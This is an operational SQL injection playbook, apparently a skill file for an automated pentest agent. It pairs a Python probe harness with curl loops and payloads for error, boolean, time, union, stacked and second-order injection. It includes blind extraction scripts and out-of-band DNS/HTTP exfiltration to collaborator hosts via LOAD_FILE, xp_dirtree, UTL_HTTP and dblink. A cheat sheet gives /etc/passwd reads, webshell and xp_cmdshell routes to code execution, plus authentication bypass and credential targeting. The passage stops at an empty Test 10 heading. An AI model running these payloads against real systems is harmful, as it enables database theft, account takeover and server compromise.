---
name: sql-injection
category: vulnerabilities
aliases: ["sql-injection", "database error on quote", "quote in search box"]
description: Executable SQL injection procedure across union, error, boolean, time and out-of-band channels for MySQL, PostgreSQL, MSSQL, Oracle and SQLite, with query-shape probes, oracle calibration, filter bypass, a decision tree, the evidence bar and the platform handoff.
depends_on: [blind-oracle-harness]
---

# SQL Injection

SQL injection stays durable because it is a construction defect, not a payload class. Modern exploitation moves through parser differentials, ORM and query-builder edges, JSON/JSONB/CTE/window surfaces, out-of-band exfiltration and subtle blind channels. Every string concatenation into SQL is suspect, including the ones the ORM is supposed to have removed.

## Mechanism: the assumption that breaks

| Mechanism | The assumption that breaks | What you can see | First move |
|---|---|---|---|
| Value concatenation | "The parameter is data, not syntax" | Quote changes parser state: error text, status class, length class | Quote family, then the benign/bad disambiguation |
| Numeric context | "An integer cannot carry syntax" | No quote needed; arithmetic or comparison changes the row set | `1 AND 1=1` / `1 AND 1=2`, `1-0`, `1*1` |
| LIKE and search builders | "The search term is only a substring" | Term with `%` or `_` changes the result set beyond the match | `q=%` versus `q=zzzz`, then boolean pairs |
| ORDER BY / GROUP BY identifier | "The column must exist, so it is safe" | Sorting by an expression changes order or errors | `ORDER BY 1`, `ORDER BY (SELECT 1)`, `CASE WHEN` channel |
| Identifier position (`whereRaw`, `orderByRaw`, table/column name from input) | "Only values need binding" | Error mentions an unknown column, or order changes | Break out with backtick/quote, then subquery |
| JSON or array leaf | "The API shape is the validation" | Leaf value behaves like a SQL fragment | `?data={"acctid":"1 AND 1=2"}`, `groups[]=x` |
| Bulk import and report filters | "Each cell is inserted, not selected" | Imported value changes a later query's behaviour | Sentinel string, then trigger the reader |
| Header logged to the database | "Headers are metadata" | `User-Agent`/`Referer`/`X-Forwarded-For` quote changes stored state | Header-only time or boolean pair |
| Second-order storage | "Stored safely once means safe forever" | Stored value changes a different endpoint later | Sentinel in, trigger out |
| ORM filter DSL | "Sanitizing known keys sanitizes the query" | Unknown filter key reaches the query builder | Add an operator or traversal key |
| Emulated prepared statements | "`prepare` means native binding" | Placeholder error or identifier injection | `?%00` style probe, then UNION |
| Truncation and type juggling | "The column length and the comparison are the same check" | Registration truncates; login matches a different row | Oversized value then log in as the truncated identity |
| LLM-mediated query builder | "The model is a safety layer" | Same request gives different results across repeats | Ten identical sends, then a two-value boolean oracle |
| Length or grammar filter | "Rejected payload means no injection" | Short equivalent payload behaves differently from a long one | Binary search the accepted length |

## Attack Surface

**Databases**
- Classic relational: MySQL/MariaDB, PostgreSQL, MSSQL, Oracle, SQLite
- Newer surfaces: JSON/JSONB operators, full-text/search, geospatial, window functions, CTEs, lateral joins

**Integration paths**
- ORMs, query builders, stored procedures
- Search servers, reporting and export engines, database HTTP gateways

**Input locations**
- Path, query, body, header, cookie
- Mixed encodings (URL, JSON, XML, multipart)
- Identifier versus value: table/column names (quoting and escaping rules) versus literals (quote and CAST rules)
- Query builders: `whereRaw`/`orderByRaw`, string templates in ORMs
- JSON coercion or array containment operators
- Batch/bulk endpoints and report generators that embed filters directly
- Structured filter languages handed to the server (`$filter`, OData, RSQL, GraphQL `where`), and AI features with SQL tool access

## Discovery Signals

| Signal | Where to find | Why it is vulnerable |
|---|---|---|
| Error mentioning SQL syntax, column count or a quote | Any body/header after a quote probe | Backend concatenates input into SQL without parameterization |
| Numeric ids in path segments (`/users/123`, `/lead/<uuid>`) | PUT/DELETE/PATCH path params, REST resource ids | Devs trust the id shape and skip the ORM: manual `WHERE id='<path>'` |
| `search`, `q`, `query`, `keyword`, `filter`, `term` params | Search bars, autocomplete, listing pages | `LIKE '%<input>%'` built by concatenation in legacy PHP/Java |
| `sort`, `order`, `orderBy`, `groupBy`, `field` params | Table/list/grid pages with column sorting | ORDER BY/GROUP BY cannot use bound parameters in many dialects |
| `offset`, `limit`, `rnum`, `page`, `start`, `from` params | Paginated lists, infinite scroll APIs | Integer-context concat, no quote required, WAFs miss it |
| Bulk import or CSV upload accepting user data | Admin panels, import wizards, batch endpoints | Each cell flows into INSERT without per-cell parameterization |
| Report builder or export with dynamic filters | BI dashboards, analytics exporters | Filter predicates assembled from user-chosen columns and operators |
| `Referer`, `User-Agent`, `X-Forwarded-For`, `Accept-Language` | Any page with analytics or logging | Server does `INSERT INTO access_log VALUES(..., '<header>', ...)` |
| Custom OAuth endpoints (`/api/v1/token`, `/auth/login`) | Auth/identity surfaces of custom-built OAuth | `WHERE refresh_token = '<input>'` lookup by concatenation |
| JSON-wrapped params (`?data={"acctid":"123"}`) | APIs accepting serialized structures | JSON is deserialized server side and the leaf is concatenated |
| Array params (`groups[]=1&groups[]=2`) | PHP apps with multi-select or checkbox groups | `implode(", ", $array)` into an `IN()` clause with no per-element escape |
| Response differs for `AND 1=1` versus `AND 1=2` | Any param that returns variable-length content | Boolean-controllable predicate proves injection with no error leak |
| Server-evaluated filter expressions (`$filter`, `where`) | API JSON/ODATA clients | The expression is evaluated as a query language, not parsed as data |
| Time-series or cache HTTP ports (7000, 7199, 9042, 27017, 6379, 9200) | Service sweep | The datastore's HTTP port can be an evaluator, not a viewer |

## Required probe matrix (completion gate)

A SQLi cell is complete only when every probe below has a verdict with evidence for
positive and negative. Keep the matrix in the run notes; one probe with a verdict is not
a tested parameter, and a missing probe is a respawn, not a negative.

| Probe | What it proves |
|---|---|
| `error` | quote/comment changes the parser or the error path |
| `boolean` | a true/false payload pair changes the response |
| `time` | a DB-specific delay changes timing |
| `union` | column count and type mapping are reachable |
| `stacked` | stacked statements where the driver supports them |
| `fingerprint` | engine, version and comment syntax identified |
| `waf-bypass` | encoding, case and comment bypass attempted |
| `second-order` | stored input is used by a later query |
| `orm` | numeric and string ORM parameterization boundaries |

Each probe needs two distinct payload families (for example quote plus escape, or two
boolean pairs). A single payload family leaves the probe incomplete. Do not report
"SQLi tested" from one quote.

## Decision tree

```
response to a single quote or to 1 AND 1=2
|-- SQL parser error text, or status/length class moved
|   |-- the error names or echoes your token
|   |   +-- error-based: benign value clean, metacharacter errors -> CONFIRMED (Test 2)
|   |-- error text absent, but status or length class moved
|   |   +-- blind: build a boolean or time channel (Tests 3, 4)
|   +-- engine named in the error or in a banner
|       +-- rotate dialect payloads before choosing the channel (Test 8)
|-- identical response, no error
|   |-- true/false pair differs (status, len, sha, ETag)
|   |   +-- boolean channel: extract with binary search (Test 3)
|   |-- true/false pair identical, no delay
|   |   |-- response is a count, order or filtered listing
|   |   |   +-- try ORDER BY / JSON / ORM expression forms (Tests 10)
|   |   |-- stored input is echoed somewhere else later
|   |   |   +-- second-order: sentinel in, trigger out (Test 9)
|   |   +-- nothing in band at all
|   |       +-- OOB: mint a token and embed it in an engine primitive (Test 7)
|   +-- SQLMap says "vulnerable but no data"
|       +-- channel problem, not absence: rebuild a deterministic oracle (Test 13)
+-- every in-band channel flat, no egress
    +-- record the negative with the matrix and move on; a later second-order
        path may reopen the parameter (record_fact with confidence inferred)
```

## Recon sequence

1. **Identify query shape** - SELECT/INSERT/UPDATE/DELETE, and whether WHERE/ORDER/GROUP/LIMIT/OFFSET exists.
2. **Determine input influence** - user input in identifiers versus values.
3. **Confirm the class** - reflective error, boolean diff, timing or out-of-band callback.
4. **Choose the quietest oracle** - prefer error or boolean over noisy time-based.
5. **Establish the extraction channel** - UNION if visible, error-based, boolean bit extraction, time, or OAST/DNS.
6. **Pivot to metadata** - version, current user, database name.
7. **Target high-value tables** - credentials, tokens, roles, then filesystem access if the privilege allows it.

## Probe harness

Save this once; every block below runs `exec(open("/tmp/obs_probe.py").read())` so each
test differs only in payload and interpretation. Stdlib only, so it runs in the image.

```bash
cat > /tmp/obs_probe.py <<'PY'
import hashlib, os, statistics, time, urllib.error, urllib.parse, urllib.request

BASE = os.environ.get("OBS_BASE", "https://target.example/api/items")
HEADERS = {"User-Agent": "Mozilla/5.0 (compatible; obsidra-probe/1)", "Accept": "*/*"}

def probe(payload=None, base=None, method="GET", body=None, headers=None,
          template="id={{p}}", timeout=30.0):
    """One request. payload=None sends the untouched baseline."""
    url, data = base or BASE, None
    if payload is not None:
        if method.upper() == "GET":
            url += ("&" if "?" in url else "?") + template.replace(
                "{{p}}", urllib.parse.quote(payload, safe=""))
        else:
            data = (body or "").encode().replace(
                b"{{p}}", urllib.parse.quote(payload, safe="").encode())
    req = urllib.request.Request(url, data=data, method=method.upper(),
                                 headers={**HEADERS, **(headers or {})})
    t0 = time.monotonic()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            raw, code, hdrs = r.read(), r.status, dict(r.headers)
    except urllib.error.HTTPError as e:
        raw, code, hdrs = e.read(), e.code, dict(e.headers or {})
    except Exception as e:
        return {"status": 0, "len": 0, "sha": "", "etag": "",
                "ms": int((time.monotonic() - t0) * 1000), "err": repr(e)}
    return {"status": code, "len": len(raw), "sha": hashlib.sha256(raw).hexdigest()[:16],
            "etag": hdrs.get("ETag", ""), "ms": int((time.monotonic() - t0) * 1000), "raw": raw}

def fmt(d):
    err = " err=" + d["err"] if d.get("err") else ""
    return "status=%s len=%s sha=%s etag=%r ms=%s%s" % (
        d["status"], d["len"], d["sha"], d["etag"], d["ms"], err)

def pair(true_payload, false_payload, n=3, **kw):
    """Send both branches n times; a boolean channel needs a stable class difference."""
    ts = [probe(true_payload, **kw) for _ in range(n)]
    fs = [probe(false_payload, **kw) for _ in range(n)]
    key = lambda d: (d["status"], d["len"], d["sha"], d["etag"])
    tk, fk = {key(d) for d in ts}, {key(d) for d in fs}
    print("true ", [fmt(d) for d in ts])
    print("false", [fmt(d) for d in fs])
    if len(tk) > 1 or len(fk) > 1:
        print("verdict: unstable, retry with n=5 and one variable")
    elif tk == fk:
        print("verdict: no boolean channel, both branches identical")
    else:
        print("verdict: boolean channel")
    return tk, fk

def timed(payload, n=5, **kw):
    samples = [probe(payload, **kw)["ms"] for _ in range(n)]
    return int(statistics.median(samples)), samples

def timed_scale(fn, magnitudes=(0, 2, 4, 8), n=3):
    """fn(seconds) -> payload. A real delay primitive scales with the magnitude."""
    out = {}
    for m in magnitudes:
        med, samples = timed(fn(m), n=n)
        out[m] = med
        print("magnitude=%s median_ms=%s samples=%s" % (m, med, samples))
    return out

def bisect_char(oracle, lo=32, hi=126):
    """oracle(mid) -> True when the code point is <= mid. About 7 calls per character."""
    while lo < hi:
        mid = (lo + hi) // 2
        if oracle(mid):
            hi = mid
        else:
            lo = mid + 1
    return chr(lo)

def note(path, line):
    with open(path, "a") as fh:
        fh.write(line.rstrip() + "\n")
PY
```

Evidence rule for every block: keep the payload, the full row from `fmt()`, and the
sample list. `record_fact` takes the one-line version of the same thing.

## Test 1: Baseline and capture discipline

Three identical untouched requests first; a channel you cannot calibrate is not a
channel. Also check whether the platform already captured the request before re-sending
it.

```bash
# platform: reuse captured traffic before sending anything again
# traffic_search(host="target.example", contains="api/items", body_contains="id=")
# traffic_get(id="<row id>")

T=https://target.example
for i in 1 2 3; do
  curl -sS -o /tmp/base.$i -D /tmp/base.$i.h \
    -w "status=%{http_code} len=%{size_download} ttfb=%{time_starttransfer} total=%{time_total}\n" \
    "$T/api/items?id=1"
done
sha256sum /tmp/base.1 /tmp/base.2 /tmp/base.3
grep -iE '^(etag|content-length|content-type|x-powered-by|server):' /tmp/base.1.h
```

Interpretation:
- Different `sha256` for identical requests means the page is dynamic or non-deterministic; use length and status classes, and repeat every payload.
- Identical hashes plus an ETag mean the server can answer 304 to a cache, which shows injection that changes content and not `Last-Modified`.
- A `Vary` on a payload-carrying header, or a CDN header (`cf-cache-status`, `x-cache`), means a cache can replay a response and hide the oracle; hold the injected value and add a cache buster.

```python
python3 - <<'PY'
exec(open("/tmp/obs_probe.py").read())
rows = [probe(None) for _ in range(3)]
print([fmt(d) for d in rows])
note("/tmp/sqli_log.tsv", "baseline\t" + fmt(rows[0]).replace("\t", " "))
PY
```

## Test 2: Error channel

A database parser error is positive confirmation: the payload reached the engine and
broke the query. The trap is that on JSON and structured APIs the error echoes the field
or value you control (`syntax error at or near "<your-param>"`), so it reads like your own
malformed request and gets dismissed. A request-validation layer rejects the whole
request shape; a SQL parser tried to execute your input.

```bash
T=https://target.example
for p in "'" '"' '\' "')" "''" '%27' "';" "1'" "1''"; do
  enc=$(python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1],safe=""))' "$p")
  printf '%-8s ' "$p"
  curl -sS -o /tmp/err.out -w 'status=%{http_code} len=%{size_download}\n' \
    "$T/api/items?id=$enc"
done
```

Cross-engine parser-error signatures (the response references SQL parsing, not HTTP or
schema validation):
- `syntax error at or near "..."`, `unterminated quoted string`, `unrecognized token` (PostgreSQL, SQLite)
- `you have an error in your SQL syntax` (MySQL, MariaDB)
- `quoted string not properly terminated`, `ORA-00933`, `ORA-00936` (Oracle)
- any message that echoes your injected token or keyword inside a parse error

One-request disambiguation: resend the same request with a benign value for that input.
Benign clean plus metacharacter parser error means injection, file it as error-based. Only
if both values error identically is it genuinely your request shape.

```python
python3 - <<'PY'
exec(open("/tmp/obs_probe.py").read())
# template targets a JSON body: probe(method="POST", body='{"acctid":"{{p}}"}' ...)
test  = '{"acctid":"1"}'          # benign
break_ = '{"acctid":"1\\"}"}'     # metacharacter, JSON-escaped for transport
for label, payload in (("benign", "1"), ("meta", '1"'), ("union", "1 UNION SELECT 1")):
    d = probe(payload, method="POST", body='{"acctid":"{{p}}"}',
              headers={"Content-Type": "application/json"})
    print(label, fmt(d), d["raw"][:200])
    note("/tmp/sqli_log.tsv", "error\t%s\t%s" % (label, fmt(d)))
PY
```

## Test 3: Boolean channel

Pair requests that differ only in predicate truth; then diff status, length, body hash
and ETag. A single pair that differs once is not a channel: three samples each, and a
third payload family to rule out a coincidence.

```bash
T=https://target.example
for p in "1 AND 1=1" "1 AND 1=2" "1 AND 2=3" "1' AND '1'='1" "1' AND '1'='2"; do
  enc=$(python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1],safe=""))' "$p")
  curl -sS -o /tmp/bool.out -D /tmp/bool.h -w "$p status=%{http_code} len=%{size_download}\n" \
    "$T/api/items?id=$enc"
  grep -i '^etag:' /tmp/bool.h
done
```

```python
python3 - <<'PY'
exec(open("/tmp/obs_probe.py").read())
pair("1 AND 1=1", "1 AND 1=2", n=3)
pair("1' AND '1'='1", "1' AND '1'='2", n=3)
# quote-free numeric context: identical request shape, one comparison flipped
pair("1 AND (SELECT 1)=(SELECT 1)", "1 AND (SELECT 1)=(SELECT 2)", n=3)
PY
```

Extraction with binary search, after the channel is stable. Keep a per-position note so
`record_fact` can cite the extraction log; then confirm the reconstructed string with one
full equality payload (SUBSTR past the end returns NULL, which looks like a wrong guess).

```python
python3 - <<'PY'
exec(open("/tmp/obs_probe.py").read())
from functools import cache
TRUE = probe("1 AND 1=1")["sha"]
def holds(payload):
    return probe(payload)["sha"] == TRUE
def prefix(pos, mid):
    # MySQL; swap the metadata query for the engine identified in Test 8
    q = ("(SELECT table_name FROM information_schema.tables "
         "WHERE table_schema=database() LIMIT 1)")
    return "1 AND (SELECT ASCII(SUBSTRING((%s),%d,1)))<=%d" % (q, pos, mid)
name = "".join(bisect_char(lambda mid: holds(prefix(pos, mid))) for pos in range(1, 9))
print("first table:", name)
# full-equality confirmation: must be the true branch
print("confirm:", holds("1 AND (SELECT table_name FROM information_schema.tables "
                        "WHERE table_schema=database() LIMIT 1)='%s'" % name))
note("/tmp/sqli_log.tsv", "boolean_extract\ttable\t%s" % name)
PY
```

## Test 4: Time channel

Use the smallest delay that clears jitter (2 to 3 seconds, not 30), scale it over two
magnitudes, and keep a negative control in the same window. Gate the delay inside a
subquery so unrelated latency in the endpoint does not fire it.

```bash
T=https://target.example
p="1 AND (SELECT 1 FROM (SELECT SLEEP(4))x)"
curl -sS -o /dev/null -w "baseline total=%{time_total}\n" "$T/api/items?id=1"
curl -sS -o /dev/null -w "payload  total=%{time_total}\n" --get \
  --data-urlencode "id=$p" "$T/api/items"
```

```python
python3 - <<'PY'
exec(open("/tmp/obs_probe.py").read())
# scaling: true delay grows with the magnitude, load does not
timed_scale(lambda s: "1 AND (SELECT 1 FROM (SELECT SLEEP(%d))x)" % s, (0, 2, 4, 8), n=3)
# false branch control: same shape, condition cannot be true
print("false", timed("1 AND (SELECT 1 FROM (SELECT SLEEP(4))x WHERE 1=2)", n=3))
# conditional gate: delay only when the subquery predicate holds
print("gated", timed("1 AND (SELECT SLEEP(4) FROM (SELECT 1)x WHERE (SELECT 1)=1)", n=3))
PY
```

Per-engine delay primitives, with the false branch kept:

| Engine | True branch | False branch |
|---|---|---|
| MySQL | `... AND SLEEP(4)` | `... AND IF(1=2,SLEEP(4),0)` |
| MySQL (SLEEP filtered) | `... AND BENCHMARK(50000000,SHA1('x'))` | `... AND IF(1=2,BENCHMARK(50000000,SHA1('x')),0)` |
| PostgreSQL | `... AND (SELECT pg_sleep(4))` | `... AND (SELECT CASE WHEN 1=2 THEN pg_sleep(4) ELSE 0 END)` |
| MSSQL | `...; WAITFOR DELAY '0:0:4'--` | `... AND 1=(CASE WHEN 1=2 THEN 1 ELSE (SELECT 1) END)` |
| Oracle | `... AND 1=DBMS_PIPE.RECEIVE_MESSAGE(CHR(97),4)` | `... AND (CASE WHEN 1=2 THEN DBMS_PIPE.RECEIVE_MESSAGE(CHR(97),4) ELSE 1 END)=1` |

Oracle note: `DBMS_LOCK.SLEEP` and `DBMS_SESSION.SLEEP` are procedures, not scalar
functions, so they cannot be used inline in SQL; use them inside a PL/SQL block
(`BEGIN DBMS_LOCK.SLEEP(4); END;` in a stacked context) or use
`DBMS_PIPE.RECEIVE_MESSAGE(CHR(97),n)` as the inline delay, which waits n seconds for a
pipe message and returns 0 on timeout.

```python
python3 - <<'PY'
exec(open("/tmp/obs_probe.py").read())
# time-based extraction: oracle(mid) is True when the code point is <= mid
def slow(mid, pos=1):
    q = "(SELECT ASCII(SUBSTRING((SELECT user()),%d,1)))<=%d" % (pos, mid)
    return probe("1 AND (SELECT SLEEP(2) FROM (SELECT 1)x WHERE %s)" % q)["ms"] > 1500
print("user prefix:", "".join(bisect_char(lambda m: slow(m, p)) for p in range(1, 6)))
PY
```

## Test 5: Union channel

Find the column count with `ORDER BY n` until it errors, then map types with `UNION SELECT`
one nullable placeholder at a time. Types must line up: use `CAST`/`CONVERT`, and coerce
to text or JSON for rendering.

```python
python3 - <<'PY'
exec(open("/tmp/obs_probe.py").read())
base = probe("1")["sha"]
for n in range(1, 12):
    d = probe("1 ORDER BY %d" % n)
    print("order_by=%-2d %s changed=%s" % (n, fmt(d), d["sha"] != base))
PY
```

```bash
T=https://target.example
# column count by placeholder growth; watch for the error/length transition
for n in 1 2 3 4 5 6; do
  cols=$(python3 -c "print(','.join(['NULL']*$n))")
  printf 'cols=%-2s ' "$n"
  curl -sS -o /tmp/u.out -w 'status=%{http_code} len=%{size_download}\n' --get \
    --data-urlencode "id=0 UNION SELECT $cols-- -" "$T/api/items"
done
```

```python
python3 - <<'PY'
exec(open("/tmp/obs_probe.py").read())
# placed value: find which column renders, then replace NULL with a marker
for pos in range(1, 7):
    cols = ["NULL"] * 6
    cols[pos - 1] = "'SQLIMARK'"
    d = probe("0 UNION SELECT " + ",".join(cols) + "-- -")
    print("pos=%d rendered=%s %s" % (pos, b"SQLIMARK" in d.get("raw", b""), fmt(d)))
# metadata through the rendered column
for expr in ("@@version", "database()", "user()"):
    d = probe("0 UNION SELECT " + ",".join(
        [expr] + ["NULL"] * 5) + "-- -")
    print(expr, fmt(d), d.get("raw", b"")[:160])
PY
```

When UNION is filtered, switch to error-based or blind rather than dropping the
parameter. Identifier quoting is a separate axis: try `UNION/**/SELECT`, `UNION(SELECT...)`,
and a derived-table form when the union keyword itself is blocked.

## Test 6: Stacked queries and write primitives

Stacked statements are engine and driver dependent: MSSQL is the primary vector, PostgreSQL
supports them, MySQL only through multi-statement drivers (rare in web), Oracle through
PL/SQL blocks.

```bash
T=https://target.example
for p in "1; SELECT 1" "1; SELECT 1--" "1'; SELECT 1--" "1; WAITFOR DELAY '0:0:2'--"; do
  enc=$(python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1],safe=""))' "$p")
  curl -sS -o /tmp/st.out -w "$p -> status=%{http_code} len=%{size_download}\n" \
    "$T/api/items?id=$enc"
done
```

```python
python3 - <<'PY'
exec(open("/tmp/obs_probe.py").read())
# second statement beam: the first result is unchanged, the second changes timing
print("stacked true", timed("1; SELECT CASE WHEN 1=1 THEN 1 ELSE 1/0 END--", n=3))
print("stacked false", timed("1; SELECT CASE WHEN 1=2 THEN 1 ELSE 1/0 END--", n=3))
PY
```

Write primitives, in order of evidence value within scope:
- Authentication bypass: inject OR tautology or a subselect into a login check; prove with a second account that the session is a real principal.
- Durable update: role, plan or feature flag when UPDATE is injectable; confirm the post-state in a fresh request.
- File write: `INTO OUTFILE`/`DUMPFILE`, `COPY TO`, `xp_cmdshell` redirection; prove with a read-back, then stop.
- Job or procedure abuse: schedule or create procedures only when permissions allow it, and stop at the execution proof.

## Test 7: Out-of-band channel

Use OAST when no in-band oracle exists and the response path is strict. The platform
collaborator is the channel: mint a token, put the URL (or the token as a DNS label) inside
the engine primitive, then poll for the hit. Out-of-band SQLi without a recorded callback is
quarantined by the recorder, so an empty `oob_hits` means record a fact, not a finding.

```bash
# platform first: oob_create(purpose="OOB SQLi in /api/items id", ttl_minutes=30)
# then read token, url and host_hint from the result before building the payload
```

```bash
T=https://target.example
TOKEN=replace-with-token        # from oob_create
HOST=replace-with-host-hint     # from oob_create
# MySQL: UNC path in LOAD_FILE resolves as a DNS label on Windows targets
curl -sS -o /dev/null --get --data-urlencode \
  "id=1 AND (SELECT LOAD_FILE(CONCAT('\\\\\\\\',(SELECT database()),'.$TOKEN.$HOST\\\\a')))" \
  "$T/api/items"
# MSSQL: xp_dirtree makes the resolver ask for the label
curl -sS -o /dev/null --get --data-urlencode \
  "id=1; EXEC xp_dirtree '\\\\$TOKEN.$HOST\\a'--" "$T/api/items"
# Oracle: UTL_HTTP from a PL/SQL block, subselect limited to 4000 bytes
curl -sS -o /dev/null --get --data-urlencode \
  "id=1 AND (SELECT UTL_HTTP.REQUEST('http://$TOKEN.$HOST/') FROM DUAL) IS NOT NULL" \
  "$T/api/items"
```

```python
python3 - <<'PY'
exec(open("/tmp/obs_probe.py").read())
TOKEN, HOST = "replace-with-token", "replace-with-host-hint"
# data carried in DNS labels: 63 bytes per label, 253 per name, encode hex or base32
def drain(expr, chunk=28):
    labels = "(SELECT %s)" % expr
    return ("1 AND (SELECT LOAD_FILE(CONCAT('\\\\\\\\',HEX(%s),'.%d.%s.%s\\\\a')))"
            % (expr, 0, TOKEN, HOST))
print(drain("(SELECT user())"))
# PostgreSQL: dblink resolves the host in the connection string
print("1 AND (SELECT 1 FROM dblink('host=%s.%s dbname=postgres',"
      "'SELECT 1') AS t(x int)) IS NOT NULL" % (TOKEN, HOST))
PY
```

```bash
# platform: poll; reuse after_id, wait up to 120 seconds, newest first
# oob_hits(token="<token>", after_id=0, wait_seconds=60, limit=50)
```

Data carrying rules:
- Token first label, data after it; the collaborator matches the token label, so a data label must never look like the token.
- DNS is case-insensitive: hex or lowercase base32 only, never read resolver casing as data.
- Chunk with a zero-padded sequence, one token per chunk or a short TTL per attempt.
- `remote_addr` on a DNS hit is the recursive resolver, not the target; quote the host and qtype instead.
- A hit proves the target resolved or fetched, not that data came back. For data, use a subquery inside the label and confirm the hit's host carries it.

## Test 8: Fingerprint and engine primitives

Fingerprint by function success and failure, not by error text alone, and require two
independent signals. Then pick the extraction syntax for that engine.

```python
python3 - <<'PY'
exec(open("/tmp/obs_probe.py").read())
probes = {
    "mysql":    ["1 AND SLEEP(1)", "1 AND @@version IS NOT NULL", "1 AND CONNECTION_ID()>0"],
    "postgres": ["1 AND (SELECT pg_sleep(0)) IS NOT NULL", "1 AND version() IS NOT NULL",
                 "1 AND current_schema() IS NOT NULL"],
    "mssql":    ["1 AND @@version IS NOT NULL", "1; WAITFOR DELAY '0:0:1'--",
                 "1 AND db_name() IS NOT NULL"],
    "oracle":   ["1 AND (SELECT 1 FROM DUAL)=1", "1 AND SYS_CONTEXT('USERENV','SESSION_USER') IS NOT NULL",
                 "1 AND DECODE(1,1,1,0)=1"],
    "sqlite":   ["1 AND sqlite_version() IS NOT NULL", "1 AND randomblob(4) IS NOT NULL"],
}
for engine, payloads in probes.items():
    out = [probe(p, headers={"User-Agent": "obsidra-fp"}) for p in payloads]
    print(engine, [fmt(d) for d in out])
PY
```

Engine primitives, for extraction and for impact:

### MySQL
- Version/user/db: `@@version`, `database()`, `user()`, `current_user()`
- Error-based: `extractvalue()`/`updatexml()` (older), JSON functions for error shaping
- File IO: `LOAD_FILE()`, `SELECT ... INTO DUMPFILE/OUTFILE` (requires FILE privilege and a writable `secure_file_priv`)
- OOB/DNS: `LOAD_FILE(CONCAT('\\\\',database(),'.attacker.tld\\a'))`
- Time: `SLEEP(n)`, `BENCHMARK`
- JSON: `JSON_EXTRACT`/`JSON_SEARCH` with crafted paths; GIS functions sometimes leak

### PostgreSQL
- Version/user/db: `version()`, `current_user`, `current_database()`
- Error-based: raise through unsupported casts or division by zero; `xpath()` errors in xml2
- OOB: `COPY (program ...)` or dblink/foreign data wrappers when enabled; http extensions
- Time: `pg_sleep(n)`
- Files: `COPY table TO/FROM '/path'` (superuser), `lo_import`/`lo_export`
- JSON/JSONB: `->`, `->>`, `@>`, `?|` with lateral/CTE for blind extraction

### MSSQL
- Version/db/user: `@@version`, `db_name()`, `system_user`, `user_name()`
- OOB/DNS: `xp_dirtree`, `xp_fileexist`; HTTP through OLE automation (`sp_OACreate`) when enabled
- Exec: `xp_cmdshell` (often disabled), `OPENROWSET`/`OPENDATASOURCE`
- Time: `WAITFOR DELAY '0:0:5'`; heavy functions cause measurable delays
- Error-based: convert/parse errors, divide by zero, `FOR XML PATH` leaks

### Oracle
- Version/db/user: banner from `v$version`, `ora_database_name`, `user`
- OOB: `UTL_HTTP`/`DBMS_LDAP`/`UTL_INADDR`/`HTTPURITYPE` (permission dependent)
- Time: `dbms_lock.sleep(n)` (procedure: wrap in a scalar subquery)
- Error-based: `to_number`/`to_date` conversions, `XMLType`
- File: `UTL_FILE` with directory objects (privileged)

### Database-specific cheat sheet

| Technique | MySQL | PostgreSQL | MSSQL | Oracle | SQLite |
|---|---|---|---|---|---|
| String concat | `CONCAT(a,b)`, `'a' 'b'` | `a\|\|b` | `a+b` | `a\|\|b` | `a\|\|b` |
| Conditional | `IF(c,t,f)` | `CASE WHEN c THEN t ELSE f END` | `CASE WHEN c THEN t ELSE f END` | `CASE WHEN c THEN t ELSE f END` | `CASE WHEN c THEN t ELSE f END` |
| Subquery exfil | `(SELECT x FROM t LIMIT 1)` | `(SELECT x FROM t LIMIT 1)` | `(SELECT TOP 1 x FROM t)` | `(SELECT x FROM t WHERE ROWNUM=1)` | `(SELECT x FROM t LIMIT 1)` |
| Stacked queries | Supported (rare in web) | Supported | Yes (primary vector) | Via PL/SQL blocks | Supported |
| File read | `LOAD_FILE('/etc/passwd')` | `pg_read_file()` (superuser) | `OPENROWSET(BULK...)` | `UTL_FILE.GET_LINE` | N/A |
| DNS exfil | `LOAD_FILE('\\\\data.attk\\a')` | `dblink('host=data.attk')` | `xp_dirtree '\\\\data.attk\\a'` | `UTL_HTTP.REQUEST('http://data.attk')` | N/A |
| RCE path | `INTO OUTFILE` webshell | `COPY ... FROM PROGRAM` | `xp_cmdshell` | `DBMS_SCHEDULER` job | N/A |

Engine false signals that are not absence of the engine: a `FROM DUAL` success does not
prove Oracle (MySQL accepts it), `IF()`/`IIF()` failing does not prove absence of a dialect
because a WAF or translation layer may be rewriting the payload, and `ROWNUM=2` returning
nothing in Oracle is normal row addressing, not "no rows".

## Test 9: Second-order SQLi

Injected data is stored safely once and used unsafely in a different query context later;
the injection and the trigger are separated in time and endpoint. Inject a sentinel and a
delay payload into the stored field, then trigger the reader.

Common patterns:
- Username or display name stored, later concatenated into an admin search or user-listing query
- Profile field (bio, company, address) stored, later used in a report generator `WHERE` clause
- CSV or bulk-imported data staged, later `SELECT INTO` or batch-processed with concatenation
- Comment or feedback stored, then an admin dashboard filters with `LIKE '%<text>%'`
- A SQLi result written to database column A, then column A read by a feature that builds its own SQL from it (nested SQLi: the first result controls a URL builder that reaches an internal API with its own query)

```bash
T=https://target.example
S="obs$(date +%s)"          # unique sentinel per attempt
# 1) store: benign sentinel first, then a delay payload under a second field
curl -sS -o /tmp/s1 -w "store benign %{http_code}\n" -X POST "$T/api/profile" \
  -H 'Content-Type: application/json' -d "{\"bio\":\"$S\"}"
curl -sS -o /tmp/s2 -w "store meta   %{http_code}\n" -X POST "$T/api/profile" \
  -H 'Content-Type: application/json' \
  -d "{\"bio\":\"$S' AND (SELECT 1 FROM (SELECT SLEEP(4))x)-- -\"}"
# 2) trigger the reader (admin search, report, export, listing)
curl -sS -o /dev/null -w "trigger benign total=%{time_total}\n" "$T/admin/users?q=$S"
curl -sS -o /dev/null -w "trigger meta   total=%{time_total}\n" "$T/admin/users?q=$S"
```

```python
python3 - <<'PY'
exec(open("/tmp/obs_probe.py").read())
# trigger the same stored value repeatedly: medians must separate, not one sample
import time
sentinel = "obs" + str(int(time.time()))
print("store:", fmt(probe(sentinel, method="POST", body='{"bio":"{{p}}"}',
                           headers={"Content-Type": "application/json"})))
print("trigger benign:", timed(sentinel, n=3))
print("trigger median after payload is the second measurement to compare")
PY
```

Detection discipline: if the delay shows up only on the second request, second-order is
confirmed. Mark stored fields with unique sentinels, search the later responses for them,
and grep the server logs for the sentinel when log access is in scope. A sentinel that
renders unescaped is an XSS candidate on its own, which is a different finding.

## Test 10: ORM, query builder and identifier contexts

